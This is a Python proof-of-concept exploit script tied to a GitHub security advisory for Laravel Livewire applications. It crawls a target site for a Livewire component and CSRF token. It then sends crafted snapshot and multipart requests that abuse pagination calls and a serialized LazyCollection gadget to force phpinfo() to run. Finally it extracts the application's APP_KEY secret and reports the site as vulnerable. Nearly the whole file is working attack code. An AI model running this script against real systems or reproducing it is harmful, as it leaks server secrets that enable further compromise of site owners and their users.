#!/usr/bin/env python3
# Joshua van der Poll (HackIndex) - GHSA-cj62-77f8-5j8p
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0"


def fetch(opener, url):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    try:
        with opener.open(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as r:
        return r.code, r.read().decode("utf-8", "replace")


def send(opener, url, body, content_type, token, referer):
    req = urllib.request.Request(url, data=body, method="POST")
    req.add_header("Content-Type", content_type)
    req.add_header("X-Livewire", "true")
    req.add_header("Accept", "application/json")
    req.add_header("User-Agent", UA)
    if token:
        req.add_header("X-CSRF-TOKEN", token)
    if referer:
        req.add_header("Referer", referer)
    try:
        with opener.open(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as r:
        return r.code, r.read().decode("utf-8", "replace")


def snapshot_in(text):
    try:
        s = json.loads(text)["components"][0]["snapshot"]
        return s if isinstance(s, str) else None
    except (ValueError, KeyError, IndexError, TypeError):
        return None


def find_component(opener, base):
    status, text = fetch(opener, base + "/")
    candidates = [None] + re.findall(r'<a\b[^>]*?\bhref="([^"#]+)', text, re.I)
    host = urllib.parse.urlsplit(base).netloc
    seen = {base + "/"}
    for link in candidates:
        if link is not None:
            url = urllib.parse.urljoin(base + "/", html.unescape(link))
            if url in seen or len(seen) > 25 or urllib.parse.urlsplit(url).netloc != host:
                continue
            seen.add(url)
            status, text = fetch(opener, url)
        if status != 200:
            continue
        endpoint = re.search(r'data-update-uri="([^"]+)"', text) or re.search(
            r"(livewire-[a-f0-9]+)/livewire", text
        )
        if not endpoint:
            continue
        uri = (
            endpoint.group(1)
            if endpoint.re.pattern.startswith("data")
            else "/" + endpoint.group(1) + "/update"
        )
        token = re.search(r'data-csrf="([^"]*)"', text) or re.search(r'csrf="([^"]+)"', text)
        for found in re.findall(r'wire:snapshot="([^"]+)"', text):
            state = html.unescape(found)
            if '"paginators"' in state:
                return state, urllib.parse.urljoin(base + "/", html.unescape(uri)), (html.unescape(token.group(1)) if token else "")
    return None


def leak_phpinfo(base):
    name, key, cls = "hx", "leak", "Illuminate\\Support\\LazyCollection"
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    found = find_component(opener, base)
    if not found:
        return None
    state, endpoint, token = found

    status, text = send(
        opener, endpoint,
        json.dumps({"_token": token, "components": [{"snapshot": state, "updates": {}, "calls": []}]}).encode(),
        "application/json", token, "",
    )
    state = snapshot_in(text) or state

    call = "components[0][calls][%d][%s]"
    query = urllib.parse.urlencode([
        ("components[0][snapshot]", state),
        ("components[0][updates][paginators.%s]" % name, "1"),
        (call % (0, "method"), "setPage"),
        (call % (0, "params") + "[pageName]", name),
        (call % (1, "method"), "getPage"),
        (call % (1, "params") + "[0]", name + "." + key),
    ])
    tag = urllib.parse.urlencode([
        ("%s[%s][0]" % (name, key), ""),
        ("%s[%s][1][s]" % (name, key), "elcln"),
        ("%s[%s][1][class]" % (name, key), cls),
        ("%s[%s][1][modelClass]" % (name, key), ""),
    ])
    boundary = "hx/json"
    body = (
        '--%s\r\nContent-Disposition: form-data; name="%s"; filename="page.txt"\r\n'
        "Content-Type: text/plain\r\n\r\npage\r\n--%s--\r\n"
        % (boundary, call % (0, "params") + "[page]", boundary)
    ).encode()
    status, text = send(
        opener, endpoint + "?" + query, body,
        'multipart/form-data; boundary="%s"' % boundary,
        token, base + "/?" + tag,
    )
    signed = snapshot_in(text)
    if status == 404 or not signed:
        return None

    calls = [
        {"method": "getPage", "params": ["%s.%s.source" % (name, key)]},
        {"method": "getPage", "params": [name]},
        {"method": "setPage", "params": [1, name]},
    ]
    referer = base + "/?" + urllib.parse.urlencode([("%s[%s][source]" % (name, key), "phpinfo")])
    status, text = send(
        opener, endpoint,
        json.dumps({"_token": token, "components": [{"snapshot": signed, "updates": {"paginators.%s.%s" % (name, key): []}, "calls": calls}]}).encode(),
        "application/json", token, referer,
    )
    if not (re.search(r"<title>[^<]*phpinfo\(\)</title>", text) and "PHP Version" in text):
        return None
    return text


def extract_app_key(info):
    for row in re.findall(r"<tr[^>]*>(.*?)</tr>", info, re.S):
        cells = [html.unescape(re.sub(r"<[^>]+>", "", c)).strip() for c in re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)]
        if cells and cells[0] in ("$_ENV['APP_KEY']", "$_SERVER['APP_KEY']") and len(cells) > 1:
            return cells[1].strip()
    match = re.search(r"\bAPP_KEY\b\D{0,40}(base64:[A-Za-z0-9+/=]{30,})", info)
    return match.group(1).strip() if match else None


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: %s <url>" % sys.argv[0])
        sys.exit(2)
    base = (sys.argv[1] if "://" in sys.argv[1] else "http://" + sys.argv[1]).rstrip("/")
    try:
        info = leak_phpinfo(base)
    except (urllib.error.URLError, OSError) as e:
        print("[-] no answer: %s" % getattr(e, "reason", e))
        sys.exit(2)
    if info is None:
        print("[-] %s: not vulnerable" % base)
        sys.exit(1)
    key = extract_app_key(info)
    print("[+] %s: VULNERABLE" % base)
    if key:
        print("[+] APP_KEY: %s" % key)
    else:
        print("[+] phpinfo() ran, APP_KEY not found (config cached?)")
